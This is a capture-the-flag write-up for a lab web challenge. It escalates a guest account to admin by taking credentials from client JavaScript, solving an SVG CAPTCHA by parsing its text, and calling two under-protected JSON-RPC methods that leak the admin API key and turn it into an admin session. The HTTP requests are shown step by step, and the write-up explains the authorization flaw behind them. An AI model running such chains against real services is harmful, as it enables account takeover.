# Birth of an Admin — TCS HackQuest (300 pts)

> Nobody is born an admin. They're made, one bad decision at a time. Log in as a guest. Log out as the one in charge.

**Flag (accepted):** `HQ11{843deb2ed12e9549054b95caedc9817d}`

> The `/secrets` page re-mints the flag over time. The accepted capture above is
> the value that was submitted. The screenshot below shows another rotation
> from the same exploit; a fresh value can be produced at any time with
> `python3 solve.py`.

---

## First look

The landing page has a single button: **Login as guest**.

![The landing page](screenshots/01-login.png)

The guest credentials are not hidden at all — they are in `/js/app.js`:

```js
const GUEST = { email: 'ctfplayer@hq.com', password: 'welcome123' };

const res = await fetch('/api/auth/login', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify(GUEST)
});
localStorage.setItem('hvn_token', data.token);
window.location.href = '/secrets';
```

Logging in returns a session token for user id `2` with `role: "user"`, and
`/secrets` shows the locked page:

![Guest is locked out of /secrets](screenshots/02-secrets-locked.png)

## The API docs point deeper

`/api/docs` documents the public REST API and adds one useful note: additional
internal APIs are described in a service discovery document. The login response
also advertises it with a `Link: </_discovery>; rel="service-desc"` header.

![The public API documentation](screenshots/03-api-docs.png)

`GET /_discovery` is locked:

```json
{
  "error": "discovery_locked",
  "message": "Human verification required before accessing this document.",
  "verify": "/_discovery/captcha"
}
```

## The CAPTCHA is an SVG, not a secret

`GET /_discovery/captcha` returns a challenge id plus an SVG. The arithmetic
expression is in plain `<text>` nodes inside the SVG:

![The arithmetic CAPTCHA](screenshots/04-captcha.png)

The parser concatenates the text nodes, evaluates the expression, and posts the
answer:

```http
POST /_discovery/captcha/verify
Content-Type: application/json

{"challengeId":"...","answer":63}
```

A correct answer returns a discovery token:

```json
{"X-Discovery-Token":"096302d7bdaea4f3b86f4c544fed2d0bcd6db19bd37edf82","expiresIn":600,"success":true}
```

Send it back as `X-Discovery-Token` and the document opens. It points at the
JSON-RPC endpoint `/api/rpc` and mentions a deprecated method:
`system.listAllMethods`.

## The internal method list

With the guest session token and the discovery token, the deprecated method
still works. It returns 15 methods, including three marked `_internal`:

![Discovery document and internal methods](screenshots/05-discovery-and-methods.png)

Two of them are deliberately under-protected:

| method | requiresAdmin | what it does |
|---|---|---|
| `admin.getUserDetails` | **false** | Get detailed user information by ID |
| `debug.getSessionToken` | **false** | Generate a session token for a given API key |
| `internal.getServiceConfig` | true | Get service configuration with optional secrets |

## Guest → admin in two RPC calls

Call `admin.getUserDetails` with `userId: 1` using the guest token:

```http
POST /api/rpc
Authorization: Bearer <guest session token>
X-Discovery-Token: <discovery token>
Content-Type: application/json

{"jsonrpc":"2.0","method":"admin.getUserDetails","params":{"userId":1},"id":2}
```

The admin's profile comes back with the admin API key:

```json
{
  "id": 1,
  "email": "admin@halvane.example",
  "displayName": "Halvane Admin",
  "role": "admin",
  "apiKey": "hvn_adm_bd146ce5bce4bf529cebc886c6aaa3ef0d16ac84c653c68c",
  "permissions": ["read", "write", "admin", "debug", "internal"]
}
```

Feed that key to the debug helper:

```http
POST /api/rpc
Authorization: Bearer <guest session token>
X-Discovery-Token: <discovery token>
Content-Type: application/json

{"jsonrpc":"2.0","method":"debug.getSessionToken","params":{"apiKey":"hvn_adm_..."},"id":3}
```

It returns a live admin session:

```json
{"role":"admin","userId":1,"expiresIn":3600,"sessionToken":"5dc313aa..."}
```

![Admin API key and admin session token](screenshots/06-admin-key-and-session.png)

## The flag

Use the admin session token against `/secrets`:

```http
GET /secrets
Authorization: Bearer <admin session token>
```

(or set it as the `session_token` cookie — the page accepts both).

![Admin access and the flag](screenshots/07-flag.png)

The accepted value is:

```text
HQ11{843deb2ed12e9549054b95caedc9817d}
```

## Why it works

The service registry records `requiresAdmin` on every RPC method, but the
dispatcher only enforced `requiresAuth` for `admin.getUserDetails` and
`debug.getSessionToken`. A guest token was enough to:

1. Read any user's details, including the admin's API key.
2. Turn that API key into a full admin session token.

The CAPTCHA only protected the documentation, not the RPC surface, and the
guest credentials were shipped in the client JavaScript. The deprecated
`system.listAllMethods` then advertised the internal methods that the public
`system.listMethods` hides.

## Quick reference

```bash
cd "TCS HACQUEST/Birth of an Admin"
python3 solve.py
```

`solve.py` performs the full chain — guest login, CAPTCHA, discovery, RPC
enumeration, admin key exchange, and `/secrets` — and prints the current flag.
Because the flag is re-minted over time, run it again if the portal asks for a
fresh value.
